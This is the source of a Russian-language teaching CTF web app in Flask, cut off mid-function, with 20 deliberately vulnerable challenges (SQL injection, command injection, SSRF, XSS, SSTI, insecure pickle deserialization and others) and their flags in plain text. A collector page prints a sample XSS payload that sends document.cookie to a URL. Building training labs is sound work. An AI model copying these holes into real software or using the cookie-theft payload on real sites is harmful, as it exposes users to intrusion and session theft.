#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WebCTF Lab — учебная CTF-платформа для курса по веб-пентесту.
Платформа: регистрация / логин / дашборд / скорборд / сабмит флагов / коллектор.
15 НАМЕРЕННО УЯЗВИМЫХ заданий в стиле PortSwigger.

!!! ВНИМАНИЕ: приложение СОДЕРЖИТ УЯЗВИМОСТИ НАМЕРЕННО.
    Запускать ТОЛЬКО в доверенной локальной сети (класс), не в интернете. !!!
"""
import os, re, sqlite3, secrets, hashlib, base64, json, time, urllib.parse
import pickle, io, builtins
from functools import wraps
from flask import (Flask, request, session, redirect, url_for, g,
                   make_response, Response, render_template_string)

BASE = os.path.dirname(os.path.abspath(__file__))
DB = os.path.join(BASE, "ctf.db")
FILES = os.path.join(BASE, "chal_files")

app = Flask(__name__)

def _secret_key():
    # стабильный ключ между воркерами gunicorn и рестартами (иначе сессии слетают)
    k = os.environ.get("SECRET_KEY")
    if k:
        return k
    path = os.path.join(BASE, ".secret_key")
    if os.path.exists(path):
        return open(path).read().strip()
    k = secrets.token_hex(16)
    try:
        open(path, "w").write(k)
    except Exception:
        pass
    return k

app.secret_key = _secret_key()

# --------------------------------------------------------------------------- #
#  ФЛАГИ
# --------------------------------------------------------------------------- #
FLAGS = {
    1:  "FLAG{r3c0n_r0b0ts_h1dd3n_p4th}",
    2:  "FLAG{c00k13_r0l3_t4mp3r1ng}",
    3:  "FLAG{0p3n_r3d1r3ct_byp4ss}",
    4:  "FLAG{1d0r_4cc3ss_0th3r_us3r}",
    5:  "FLAG{sql1_4uth_byp4ss_101}",
    6:  "FLAG{un10n_b4s3d_3xtr4ct10n}",
    7:  "FLAG{br0k3n_4cc3ss_c0ntr0l}",
    8:  "FLAG{p4th_tr4v3rs4l_lf1}",
    9:  "FLAG{c0mm4nd_1nj3ct10n_rc3}",
    10: "FLAG{ssrf_2_1nt3rn4l_svc}",
    11: "FLAG{r3fl3ct3d_xss_c00k13}",
    12: "FLAG{st0r3d_xss_4dm1n_pwn}",
    13: "FLAG{ss71_j1nj4_3ng1n3}",
    14: "FLAG{jwt_n0n3_4lg_byp4ss}",
    15: "FLAG{gr4phql_1ntr0sp3ct10n}",
    16: "FLAG{s0urc3_c0d3_d1scl0sur3}",
    17: "FLAG{1ns3cur3_d3s3r14l1z4t10n}",
    18: "FLAG{m4ss_4ss1gnm3nt_4dm1n}",
    19: "FLAG{csrf_n0_t0k3n_g3t}",
    20: "FLAG{c0rs_m1sc0nf1g_l34k}",
}
FLAG2ID = {v: k for k, v in FLAGS.items()}

CHALLENGES = [
    (1,  "Разведка: robots.txt",        "Recon",          50,  "Лёгкое",
        "На сайте /shop есть скрытые пути. Загляни туда, куда не должны заглядывать поисковики."),
    (2,  "Подмена cookie",              "Access Control", 75,  "Лёгкое",
        "Личный кабинет /portal/dash выдаёт контент по роли. Стань admin, не зная пароля."),
    (3,  "Open Redirect",               "Validation",     75,  "Лёгкое",
        "Эндпоинт /portal/go?next= должен вести только внутрь сайта. Уведи жертву наружу."),
    (4,  "IDOR — чужой профиль",         "Access Control", 100, "Лёгкое",
        "/portal/account?id=... показывает твой профиль. А что у других пользователей?"),
    (5,  "SQLi — обход авторизации",     "SQL Injection",  100, "Среднее",
        "Форма входа в админку магазина /shop/admin-login. Войди без пароля."),
    (6,  "SQLi — UNION-выгрузка",        "SQL Injection",  150, "Среднее",
        "Поиск товаров /shop/search?q= уязвим. Вытащи таблицу secrets."),
    (7,  "Broken Access Control",       "Access Control", 100, "Среднее",
        "Админ-панель /portal/admin-area закрыта. Но проверка прав сделана криво."),
    (8,  "Path Traversal / LFI",        "File",           125, "Среднее",
        "Скачивание файлов /shop/download?file=. Прочитай /chal_files/flag8.txt сервера."),
    (9,  "Command Injection",           "Injection",      150, "Среднее",
        "Сетевой пинг-инструмент /portal/ping?host=. Выполни постороннюю команду."),
    (10, "SSRF — внутренний сервис",     "SSRF",           150, "Среднее",
        "Импорт по URL /portal/fetch?url=. Дотянись до внутреннего сервиса."),
    (11, "Reflected XSS",               "XSS",            150, "Среднее",
        "Поиск /shop/find?q= отражает ввод. Укради cookie у админа (кнопка «отправить ссылку»)."),
    (12, "Stored XSS",                  "XSS",            175, "Сложное",
        "Гостевая книга /shop/guestbook. Админ читает все записи — укради его cookie."),
    (13, "SSTI — Jinja2",               "Injection",      175, "Сложное",
        "Превью приветствия /portal/greet?name= рендерит шаблон. Доберись до config."),
    (14, "JWT — alg:none",              "Auth",           200, "Сложное",
        "API /api/whoami выдаёт JWT. Подделай роль admin и забери флаг на /api/admin."),
    (15, "GraphQL — introspection",      "API",            175, "Сложное",
        "GraphQL API /api/graphql. Включена интроспекция — найди скрытое поле и вытащи флаг."),
    (16, "Source Code Disclosure",       "Disclosure",     100, "Среднее",
        "Разработчик оставил бэкап настроек рядом с приложением. Найди его и прочитай."),
    (17, "Insecure Deserialization",     "Injection",      200, "Сложное",
        "Cookie prefs на /portal/prefs — это сериализованный объект. Подделай роль через pickle."),
    (18, "Mass Assignment",             "API",            125, "Среднее",
        "Регистрация VIP /api/register-vip принимает JSON. Назначь себе лишнее поле."),
    (19, "CSRF",                        "Validation",     100, "Среднее",
        "Смена email /portal/update-email не защищена токеном. Поменяй email межсайтовым запросом."),
    (20, "CORS Misconfiguration",       "API",            125, "Среднее",
        "API /api/cors/secret отражает Origin с credentials. Прочитай секрет с чужого origin."),
]
CH_BY_ID = {c[0]: c for c in CHALLENGES}
TOTAL_POINTS = sum(c[3] for c in CHALLENGES)

# admin-cookie, которые «крадутся» через XSS-задания
ADMIN_COOKIES = {11: FLAGS[11], 12: FLAGS[12]}

# --------------------------------------------------------------------------- #
#  БАЗА ДАННЫХ
# --------------------------------------------------------------------------- #
def db():
    if "db" not in g:
        g.db = sqlite3.connect(DB)
        g.db.row_factory = sqlite3.Row
    return g.db

@app.teardown_appcontext
def close_db(exc):
    d = g.pop("db", None)
    if d:
        d.close()

def init_db():
    os.makedirs(FILES, exist_ok=True)
    # файл для LFI
    with open(os.path.join(FILES, "flag8.txt"), "w") as f:
        f.write(FLAGS[8] + "\n")
    with open(os.path.join(FILES, "catalog.txt"), "w") as f:
        f.write("Public product catalog — nothing secret here.\n")

    con = sqlite3.connect(DB)
    cur = con.cursor()
    cur.executescript("""
    CREATE TABLE IF NOT EXISTS users(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE, pw_hash TEXT,
        collector_token TEXT, created REAL, is_admin INTEGER DEFAULT 0);
    CREATE TABLE IF NOT EXISTS solves(
        user_id INTEGER, chal_id INTEGER, ts REAL,
        PRIMARY KEY(user_id, chal_id));
    CREATE TABLE IF NOT EXISTS collector(
        token TEXT, data TEXT, ts REAL);
    CREATE TABLE IF NOT EXISTS guestbook(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        author TEXT, message TEXT, ts REAL);
    CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
    -- таблицы для SQLi-заданий (намеренно используются с конкатенацией)
    CREATE TABLE IF NOT EXISTS shop_admins(username TEXT, password TEXT);
    CREATE TABLE IF NOT EXISTS products(id INTEGER, name TEXT, price TEXT, descr TEXT);
    CREATE TABLE IF NOT EXISTS secrets(k TEXT, v TEXT);
    -- "пользователи портала" для IDOR
    CREATE TABLE IF NOT EXISTS portal_users(id INTEGER, name TEXT, email TEXT, note TEXT);
    """)
    # миграция старых БД: добавить столбец is_admin, если его нет
    try:
        cur.execute("ALTER TABLE users ADD COLUMN is_admin INTEGER DEFAULT 0")
    except sqlite3.OperationalError:
        pass
    # дефолтное состояние состязания
    if not cur.execute("SELECT 1 FROM settings WHERE key='state'").fetchone():
        cur.execute("INSERT INTO settings VALUES('state','running')")
    if not cur.execute("SELECT 1 FROM settings WHERE key='freeze_time'").fetchone():
        cur.execute("INSERT INTO settings VALUES('freeze_time','')")
    # сид только если пусто — безопасно при нескольких воркерах gunicorn и рестартах,
    # не затирает зарегистрированных пользователей и их прогресс
    if not cur.execute("SELECT 1 FROM shop_admins LIMIT 1").fetchone():
        cur.execute("INSERT INTO shop_admins VALUES('administrator', ?)",
                    (secrets.token_hex(12),))
    if not cur.execute("SELECT 1 FROM products LIMIT 1").fetchone():
        prods = [(1, "USB-C Cable", "5.99", "Charging cable"),
                 (2, "Mechanical Keyboard", "79.00", "Blue switches"),
                 (3, "Webcam 1080p", "29.50", "Privacy shutter"),
                 (4, "Laptop Stand", "19.99", "Aluminium")]
        cur.executemany("INSERT INTO products VALUES(?,?,?,?)", prods)
    if not cur.execute("SELECT 1 FROM secrets LIMIT 1").fetchone():
        cur.execute("INSERT INTO secrets VALUES('flag', ?)", (FLAGS[6],))
    if not cur.execute("SELECT 1 FROM portal_users LIMIT 1").fetchone():
        pu = [(1, "Guest", "guest@lab.local", "Welcome aboard."),
              (2, "Alice", "alice@lab.local", "Q3 budget review notes."),
              (3, "Admin", "admin@lab.local", FLAGS[4])]
        cur.executemany("INSERT INTO portal_users VALUES(?,?,?,?)", pu)
    con.commit()
    con.close()

# --------------------------------------------------------------------------- #
#  АУТЕНТИФИКАЦИЯ ПЛАТФОРМЫ (безопасная — параметризованные запросы)
# --------------------------------------------------------------------------- #
def cur_user():
    uid = session.get("uid")
    if not uid:
        return None
    return db().execute("SELECT * FROM users WHERE id=?", (uid,)).fetchone()

def login_required(f):
    @wraps(f)
    def w(*a, **k):
        if not session.get("uid"):
            return redirect(url_for("login"))
        return f(*a, **k)
    return w

def hashpw(p):
    return hashlib.sha256(p.encode()).hexdigest()

def user_score(uid):
    rows = db().execute("SELECT chal_id FROM solves WHERE user_id=?", (uid,)).fetchall()
    return sum(CH_BY_ID[r["chal_id"]][3] for r in rows if r["chal_id"] in CH_BY_ID)

def solved_ids(uid):
    return {r["chal_id"] for r in
            db().execute("SELECT chal_id FROM solves WHERE user_id=?", (uid,)).fetchall()}

def is_admin(u):
    try:
        return bool(u and u["is_admin"])
    except (KeyError, IndexError):
        return False

def admin_required(f):
    @wraps(f)
    def w(*a, **k):
        if not is_admin(cur_user()):
            return redirect(url_for("dashboard"))
        return f(*a, **k)
    return w

# ---- настройки состязания (хранятся в БД, общие для всех воркеров) ---------- #
def get_setting(key, default=""):
    r = db().execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
    return r["value"] if r else default

def set_setting(key, value):
    db().execute(
        "INSERT INTO settings(key,value) VALUES(?,?) "
        "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(value)))
    db().commit()

def comp_running():
    return get_setting("state", "running") == "running"

def freeze_time():
    v = get_setting("freeze_time", "")
    try:
        return float(v) if v else None
    except ValueError:
        return None

def standings(cutoff=None):
    """Список (username, score, solved_count) среди игроков (не админов).
    Если cutoff задан — считаем только солвы с ts<=cutoff (заморозка скорборда)."""
    users = db().execute("SELECT id,username FROM users WHERE COALESCE(is_admin,0)=0").fetchall()
    res = []
    for u in users:
        if cutoff is None:
            rows = db().execute("SELECT chal_id FROM solves WHERE user_id=?", (u["id"],)).fetchall()
        else:
            rows = db().execute("SELECT chal_id FROM solves WHERE user_id=? AND ts<=?",
                                (u["id"], cutoff)).fetchall()
        score = sum(CH_BY_ID[r["chal_id"]][3] for r in rows if r["chal_id"] in CH_BY_ID)
        res.append((u["username"], score, len(rows)))
    return sorted(res, key=lambda x: (-x[1], x[0]))

# ---- бутстрап админ-аккаунта (креды из переменных окружения) ---------------- #
def ensure_admin():
    user = os.environ.get("ADMIN_USER", "admin")
    pw = os.environ.get("ADMIN_PASS")
    con = sqlite3.connect(DB)
    cur = con.cursor()
    row = cur.execute("SELECT id FROM users WHERE username=?", (user,)).fetchone()
    if row is None:
        if not pw:
            pw = secrets.token_urlsafe(12)
            print(f"[ADMIN CREATED] login={user}  password={pw}  "
                  f"(задай ADMIN_PASS в env, чтобы зафиксировать пароль)")
        else:
            print(f"[ADMIN READY] login={user}  (пароль из ADMIN_PASS)")
        cur.execute("INSERT INTO users(username,pw_hash,collector_token,created,is_admin) "
                    "VALUES(?,?,?,?,1)",
                    (user, hashpw(pw), secrets.token_hex(8), time.time()))
    else:
        cur.execute("UPDATE users SET is_admin=1 WHERE username=?", (user,))
        if pw:  # синхронизируем пароль с env при каждом старте
            cur.execute("UPDATE users SET pw_hash=? WHERE username=?", (hashpw(pw), user))
        print(f"[ADMIN READY] login={user}")
    con.commit()
    con.close()

# --------------------------------------------------------------------------- #
#  ШАБЛОН / ВЁРСТКА
# --------------------------------------------------------------------------- #
LAYOUT = """<!doctype html><html lang=ru><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>{{title}} · WebCTF Lab</title>
<style>
:root{--bg:#0b0e14;--panel:#11161f;--panel2:#161c28;--line:#222b3a;
--txt:#cdd6e4;--mut:#6b7686;--acc:#3ddc97;--acc2:#5b9dff;--warn:#ff7b72;--gold:#ffd166}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--txt);
font-family:ui-monospace,Menlo,Consolas,monospace;font-size:14px;line-height:1.5}
a{color:var(--acc2);text-decoration:none}a:hover{text-decoration:underline}
.nav{display:flex;align-items:center;gap:18px;padding:12px 20px;
background:var(--panel);border-bottom:1px solid var(--line);position:sticky;top:0;z-index:9}
.nav .logo{font-weight:700;color:var(--acc);letter-spacing:1px}
.nav .sp{flex:1}
.wrap{max-width:1040px;margin:0 auto;padding:24px 20px}
.card{background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:18px;margin-bottom:16px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(300px,1fr));gap:14px}
.chal{background:var(--panel2);border:1px solid var(--line);border-radius:10px;padding:16px;
display:flex;flex-direction:column;gap:8px;transition:.15s}
.chal:hover{border-color:var(--acc2);transform:translateY(-2px)}
.chal h3{margin:0;font-size:15px}
.tag{display:inline-block;font-size:11px;padding:2px 8px;border-radius:20px;
background:#1d2636;color:var(--mut);border:1px solid var(--line)}
.pts{color:var(--gold);font-weight:700}
.solved{border-color:var(--acc)!important}
.badge-solved{color:var(--acc);font-size:12px}
.desc{color:var(--mut);font-size:13px;flex:1}
input,button,select,textarea{font-family:inherit;font-size:14px}
input,textarea{background:#0c1119;border:1px solid var(--line);color:var(--txt);
border-radius:7px;padding:9px 11px;width:100%}
button,.btn{background:var(--acc);color:#06281c;border:none;border-radius:7px;
padding:9px 16px;font-weight:700;cursor:pointer}
button:hover,.btn:hover{filter:brightness(1.08)}
.btn2{background:#1d2636;color:var(--txt);border:1px solid var(--line)}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:9px 10px;border-bottom:1px solid var(--line)}
th{color:var(--mut);font-weight:600}
.bar{height:8px;background:#0c1119;border-radius:6px;overflow:hidden;border:1px solid var(--line)}
.bar>i{display:block;height:100%;background:linear-gradient(90deg,var(--acc),var(--acc2))}
.flash{padding:10px 14px;border-radius:8px;margin-bottom:14px}
.ok{background:#0f2a1e;border:1px solid var(--acc);color:var(--acc)}
.err{background:#2a1314;border:1px solid var(--warn);color:var(--warn)}
.mut{color:var(--mut)}.gold{color:var(--gold)}.acc{color:var(--acc)}
pre{background:#0c1119;border:1px solid var(--line);border-radius:8px;padding:12px;overflow:auto}
.kpi{display:flex;gap:24px;flex-wrap:wrap}
.kpi div b{font-size:22px;color:var(--acc)}
hr{border:none;border-top:1px solid var(--line);margin:16px 0}
.warnbar{background:#2a1f0e;border:1px solid var(--gold);color:var(--gold);
font-size:12px;padding:8px 20px;text-align:center}
</style></head><body>
<div class=warnbar>⚠ Учебный стенд с намеренными уязвимостями · только для локальной сети класса</div>
<div class=nav>
  <span class=logo>◢ WebCTF Lab</span>
  {% if user %}
  <a href="{{url_for('dashboard')}}">Задания</a>
  <a href="{{url_for('scoreboard')}}">Скорборд</a>
  <a href="{{url_for('collector')}}">Коллектор</a>
  {% if is_admin %}<a href="{{url_for('admin')}}" style="color:var(--gold)">⚙ Админ</a>{% endif %}
  {% if not running %}<span class=tag style="color:var(--warn);border-color:var(--warn)">⏸ приём флагов остановлен</span>{% endif %}
  <span class=sp></span>
  <span class=mut>{{user['username']}} · <span class=gold>{{score}}</span> очк.</span>
  <a href="{{url_for('logout')}}" class=mut>выход</a>
  {% else %}
  <span class=sp></span>
  <a href="{{url_for('login')}}">Вход</a>
  <a href="{{url_for('register')}}">Регистрация</a>
  {% endif %}
</div>
<div class=wrap>
{% for cat,msg in msgs %}<div class="flash {{cat}}">{{msg}}</div>{% endfor %}
{{body|safe}}
</div></body></html>"""

def page(title, body, msgs=None):
    u = cur_user()
    return render_template_string(
        LAYOUT, title=title, body=body, user=u,
        score=user_score(u["id"]) if u else 0, msgs=msgs or [],
        is_admin=is_admin(u), running=comp_running())

# --------------------------------------------------------------------------- #
#  ПЛАТФОРМА: регистрация / вход / выход
# --------------------------------------------------------------------------- #
@app.route("/")
def home():
    if session.get("uid"):
        return redirect(url_for("dashboard"))
    return redirect(url_for("login"))

@app.route("/register", methods=["GET", "POST"])
def register():
    if request.method == "POST":
        u = (request.form.get("username") or "").strip()
        p = request.form.get("password") or ""
        if not (3 <= len(u) <= 24) or not p:
            return page("Регистрация", REG_FORM,
                        [("err", "Логин 3–24 символа, пароль обязателен.")])
        try:
            tok = secrets.token_hex(8)
            db().execute(
                "INSERT INTO users(username,pw_hash,collector_token,created) VALUES(?,?,?,?)",
                (u, hashpw(p), tok, time.time()))
            db().commit()
        except sqlite3.IntegrityError:
            return page("Регистрация", REG_FORM, [("err", "Такой логин занят.")])
        row = db().execute("SELECT id FROM users WHERE username=?", (u,)).fetchone()
        session["uid"] = row["id"]
        return redirect(url_for("dashboard"))
    return page("Регистрация", REG_FORM)

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u = (request.form.get("username") or "").strip()
        p = request.form.get("password") or ""
        row = db().execute("SELECT * FROM users WHERE username=?", (u,)).fetchone()
        if row and row["pw_hash"] == hashpw(p):
            session["uid"] = row["id"]
            return redirect(url_for("dashboard"))
        return page("Вход", LOGIN_FORM, [("err", "Неверный логин или пароль.")])
    return page("Вход", LOGIN_FORM)

@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))

REG_FORM = """<div class=card style="max-width:420px;margin:40px auto">
<h2 class=acc>Регистрация</h2>
<form method=post>
<p><label class=mut>Логин</label><input name=username autofocus></p>
<p><label class=mut>Пароль</label><input name=password type=password></p>
<button>Создать аккаунт</button>
</form><p class=mut>Уже есть аккаунт? <a href="/login">Войти</a></p></div>"""

LOGIN_FORM = """<div class=card style="max-width:420px;margin:40px auto">
<h2 class=acc>Вход</h2>
<form method=post>
<p><label class=mut>Логин</label><input name=username autofocus></p>
<p><label class=mut>Пароль</label><input name=password type=password></p>
<button>Войти</button>
</form><p class=mut>Нет аккаунта? <a href="/register">Регистрация</a></p></div>"""

# --------------------------------------------------------------------------- #
#  ДАШБОРД / СКОРБОРД / САБМИТ
# --------------------------------------------------------------------------- #
@app.route("/dashboard")
@login_required
def dashboard():
    u = cur_user()
    solved = solved_ids(u["id"])
    sc = user_score(u["id"])
    pct = round(100 * len(solved) / len(CHALLENGES))
    cards = []
    for cid, title, cat, pts, diff, desc in CHALLENGES:
        s = cid in solved
        cards.append(f"""<div class="chal {'solved' if s else ''}">
        <div style="display:flex;justify-content:space-between;align-items:start">
          <h3>{title}</h3><span class=pts>{pts}</span></div>
        <div><span class=tag>{cat}</span> <span class=tag>{diff}</span></div>
        <div class=desc>{desc}</div>
        <div style="display:flex;justify-content:space-between;align-items:center">
          {'<span class=badge-solved>✓ решено</span>' if s else '<span class=mut>не решено</span>'}
          <a class="btn btn2" href="{url_for('challenge', cid=cid)}">Открыть #{cid}</a>
        </div></div>""")
    body = f"""
    <div class=card>
      <div class=kpi>
        <div><div class=mut>Очки</div><b>{sc}</b><span class=mut> / {TOTAL_POINTS}</span></div>
        <div><div class=mut>Решено</div><b>{len(solved)}</b><span class=mut> / {len(CHALLENGES)}</span></div>
        <div style="flex:1;min-width:220px"><div class=mut>Прогресс {pct}%</div>
          <div class=bar style="margin-top:8px"><i style="width:{pct}%"></i></div></div>
      </div>
    </div>
    <h2>Задания</h2>
    <div class=grid>{''.join(cards)}</div>"""
    return page("Задания", body)

@app.route("/scoreboard")
@login_required
def scoreboard():
    viewer_admin = is_admin(cur_user())
    ft = freeze_time()
    frozen = ft is not None
    # игроки видят замороженные standings; админ — всегда живые
    rows = standings(cutoff=ft if (frozen and not viewer_admin) else None)
    trs = ""
    for i, (name, sc, n) in enumerate(rows, 1):
        medal = {1: "🥇", 2: "🥈", 3: "🥉"}.get(i, f"{i}")
        me = name == cur_user()["username"]
        trs += (f"<tr style='{'background:#0f1a26' if me else ''}'>"
                f"<td>{medal}</td><td>{'<b class=acc>'+name+'</b>' if me else name}</td>"
                f"<td class=gold>{sc}</td><td class=mut>{n}/{len(CHALLENGES)}</td></tr>")
    banner = ""
    if frozen:
        banner = ("<div class='flash' style='background:#0e2230;border:1px solid var(--acc2);"
                  "color:var(--acc2)'>🧊 Скорборд заморожен"
                  + (" (вы видите живые данные как админ)" if viewer_admin else
                     " — таблица зафиксирована администратором") + "</div>")
    body = f"""<h2>Скорборд</h2>{banner}<div class=card><table>
    <tr><th>#</th><th>Игрок</th><th>Очки</th><th>Решено</th></tr>{trs}</table></div>"""
    return page("Скорборд", body)

@app.route("/submit", methods=["POST"])
@login_required
def submit():
    u = cur_user()
    flag = (request.form.get("flag") or "").strip()
    back = request.form.get("cid", type=int)
    cid = FLAG2ID.get(flag)
    if not comp_running() and not is_admin(u):
        msg = ("err", "Приём флагов остановлен администратором.")
    elif not cid:
        msg = ("err", "Неверный флаг.")
    elif cid in solved_ids(u["id"]):
        msg = ("ok", "Уже решено ранее ✓")
    else:
        db().execute("INSERT INTO solves VALUES(?,?,?)", (u["id"], cid, time.time()))
        db().commit()
        msg = ("ok", f"Верно! +{CH_BY_ID[cid][3]} очков 🎉")
    session["_flash"] = msg
    return redirect(url_for("challenge", cid=back or cid))

def challenge_page(cid, extra=""):
    c = CH_BY_ID[cid]
    u = cur_user()
    s = cid in solved_ids(u["id"])
    msgs = []
    fl = session.pop("_flash", None)
    if fl:
        msgs = [fl]
    body = f"""<a href="{url_for('dashboard')}" class=mut>← к заданиям</a>
    <div class=card><div style="display:flex;justify-content:space-between">
      <h2 style="margin:0">#{cid}. {c[1]}</h2><span class=pts style="font-size:18px">{c[3]} очк.</span></div>
      <div style="margin:6px 0"><span class=tag>{c[2]}</span> <span class=tag>{c[4]}</span>
      {'<span class=badge-solved>· ✓ решено</span>' if s else ''}</div>
      <p class=desc>{c[5]}</p></div>
    {extra}
    <div class=card><h3>Сдать флаг</h3>
      <form method=post action="{url_for('submit')}">
        <input type=hidden name=cid value="{cid}">
        <div style="display:flex;gap:10px">
          <input name=flag placeholder="FLAG{{...}}" autocomplete=off>
          <button>Проверить</button></div>
      </form></div>"""
    return page(c[1], body, msgs)

# --------------------------------------------------------------------------- #
#  КОЛЛЕКТОР (для XSS-эксфильтрации)
# --------------------------------------------------------------------------- #
@app.route("/collector")
@login_required
def collector():
    u = cur_user()
    tok = u["collector_token"]
    host = request.host
    rows = db().execute(
        "SELECT data,ts FROM collector WHERE token=? ORDER BY ts DESC LIMIT 50", (tok,)).fetchall()
    items = "".join(
        f"<tr><td class=mut>{time.strftime('%H:%M:%S', time.localtime(r['ts']))}</td>"
        f"<td><code>{r['data']}</code></td></tr>" for r in rows) or \
        "<tr><td colspan=2 class=mut>Пока пусто. Жди входящих запросов…</td></tr>"
    body = f"""<h2>Коллектор</h2>
    <div class=card><p class=mut>Твой персональный URL для приёма украденных данных (используй его в XSS-нагрузке):</p>
    <pre>http://{host}/c/{tok}</pre>
    <p class=mut>Пример нагрузки для кражи cookie:</p>
    <pre>&lt;script&gt;new Image().src="http://{host}/c/{tok}?ck="+document.cookie&lt;/script&gt;</pre>
    </div>
    <div class=card><h3>Входящие</h3><table>
    <tr><th>Время</th><th>Данные</th></tr>{items}</table></div>"""
    return page("Коллектор", body)

@app.route("/c/<tok>")
def collector_hit(tok):
    qs = request.query_string.decode("utf-8", "replace") or "(пусто)"
    db().execute("INSERT INTO collector VALUES(?,?,?)", (tok, qs[:500], time.time()))
    db().commit()
    return "1x1", 200

def admin_bot_visit(payload, chal_id):
    """
    Имитация браузера админа: вытаскиваем URL коллектора из XSS-нагрузки и
    «выполняем» эксфильтрацию, подставляя cookie админа (= флаг).
    Никакого реального JS-движка — для учебного стенда достаточно эмуляции.
    """
    m = re.search(r"/c/([A-Za-z0-9]+)", payload)
    if not m:
        return
    tok = m.group(1)
    if not db().execute("SELECT 1 FROM users WHERE collector_token=?", (tok,)).fetchone():
        return
    cookie = "session=admin; flag=" + ADMIN_COOKIES[chal_id]
    db().execute("INSERT INTO collector VALUES(?,?,?)",
                 (tok, "ck=" + cookie, time.time()))
    db().commit()

# =========================================================================== #
#  УЯЗВИМЫЕ ЗАДАНИЯ
# =========================================================================== #
@app.route("/challenge/<int:cid>")
@login_required
def challenge(cid):
    if cid not in CH_BY_ID:
        return redirect(url_for("dashboard"))
    host = request.host
    extras = {
        1: f"""<div class=card>Цель: магазин <a href="/shop">/shop</a>. Подумай, какой файл
              подсказывает поисковикам, что индексировать <i>нельзя</i>.</div>""",
        2: f"""<div class=card>Открой <a href="/portal/dash">/portal/dash</a> и посмотри
              cookie <code>role</code> в DevTools.</div>""",
        3: f"""<div class=card>Тестовая ссылка: <a href="/portal/go?next=/portal/dash">/portal/go?next=/portal/dash</a>.
              Заставь её увести на внешний домен.</div>""",
        4: f"""<div class=card>Твой профиль: <a href="/portal/account?id=1">/portal/account?id=1</a>.</div>""",
        5: f"""<div class=card>Форма: <a href="/shop/admin-login">/shop/admin-login</a>.</div>""",
        6: f"""<div class=card>Поиск: <a href="/shop/search?q=key">/shop/search?q=key</a>.
              4 колонки: id, name, price, descr.</div>""",
        7: f"""<div class=card>Панель: <a href="/portal/admin-area">/portal/admin-area</a>.
              Подсказка: фронт скрывает кнопку, но бэкенд верит заголовку/параметру.</div>""",
        8: f"""<div class=card>Скачать: <a href="/shop/download?file=catalog.txt">/shop/download?file=catalog.txt</a>.</div>""",
        9: f"""<div class=card>Пинг: <a href="/portal/ping?host=127.0.0.1">/portal/ping?host=127.0.0.1</a>.</div>""",
        10: f"""<div class=card>Импорт URL: <a href="/portal/fetch?url=http://example.com">/portal/fetch?url=...</a>.
               Где-то есть внутренний сервис <code>http://localhost:8080/</code>.</div>""",
        11: f"""<div class=card>Поиск: <a href="/shop/find?q=test">/shop/find?q=test</a>.
               Свой коллектор-URL возьми на странице <a href="/collector">Коллектор</a>.</div>""",
        12: f"""<div class=card>Гостевая: <a href="/shop/guestbook">/shop/guestbook</a>.
               Свой коллектор-URL — на странице <a href="/collector">Коллектор</a>.</div>""",
        13: f"""<div class=card>Превью: <a href="/portal/greet?name=student">/portal/greet?name=student</a>.
               Попробуй <code>{{{{7*7}}}}</code>.</div>""",
        14: f"""<div class=card>API: <a href="/api/whoami">/api/whoami</a> → JWT.
               Затем <code>/api/admin</code> с заголовком <code>Authorization: Bearer &lt;token&gt;</code>.</div>""",
        15: f"""<div class=card>Эндпоинт: <code>POST /api/graphql</code> (JSON: {{"query":"..."}}).
               Песочница: <a href="/api/graphql">/api/graphql</a>. Начни с интроспекции схемы.</div>""",
        16: f"""<div class=card>Приложение зовётся <code>app.py</code>, рядом лежит конфиг.
               Разработчики любят оставлять копии с суффиксом <code>.bak</code>. Подумай про
               <code>/portal/&lt;что-то&gt;.py.bak</code>.</div>""",
        17: f"""<div class=card>Открой <a href="/portal/prefs">/portal/prefs</a> и глянь cookie
               <code>prefs</code> в DevTools — это base64(pickle). Класс объекта можно узнать из
               задания #16 (бэкап исходника).</div>""",
        18: f"""<div class=card><code>POST /api/register-vip</code> с JSON-телом.
               Сервер ждёт name/email, но слепо принимает и другие поля.</div>""",
        19: f"""<div class=card>Форма: <a href="/portal/profile-email">/portal/profile-email</a>.
               Обновление принимает GET без CSRF-токена.</div>""",
        20: f"""<div class=card><code>GET /api/cors/secret</code>. Отправь заголовок
               <code>Origin: http://evil.com</code> и посмотри ответ и CORS-заголовки.</div>""",
    }
    return challenge_page(cid, extras.get(cid, ""))

# ---- #1 Recon: robots.txt -------------------------------------------------- #
@app.route("/shop")
def shop():
    rows = db().execute("SELECT * FROM products").fetchall()
    items = "".join(f"<tr><td>{r['id']}</td><td>{r['name']}</td><td>${r['price']}</td></tr>"
                    for r in rows)
    return Response(f"""<!doctype html><meta charset=utf-8>
    <title>Lab Shop</title><body style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h1>🛒 Lab Shop</h1><table border=0 cellpadding=6>{items}</table>
    <!-- TODO: убрать /shop/secret-admin из robots перед продакшеном -->
    <p style="color:#6b7686">© Lab Shop</p></body>""", mimetype="text/html")

@app.route("/robots.txt")
def robots():
    return Response("User-agent: *\nDisallow: /shop/secret-admin\n", mimetype="text/plain")

@app.route("/shop/secret-admin")
def secret_admin():
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#3ddc97;padding:30px">
    <h2>Hidden admin note</h2><p>Флаг: <b>{FLAGS[1]}</b></p></body>""", mimetype="text/html")

# ---- Portal базовый дашборд (#2 cookie) ------------------------------------ #
@app.route("/portal/dash")
def portal_dash():
    role = request.cookies.get("role")
    if not role:
        resp = make_response(redirect("/portal/dash"))
        resp.set_cookie("role", base64.b64encode(b"user").decode())
        return resp
    try:
        decoded = base64.b64decode(role).decode("utf-8", "replace")
    except Exception:
        decoded = "user"
    extra = (f"<p style='color:#3ddc97'>Режим администратора. Флаг: <b>{FLAGS[2]}</b></p>"
             if decoded == "admin" else
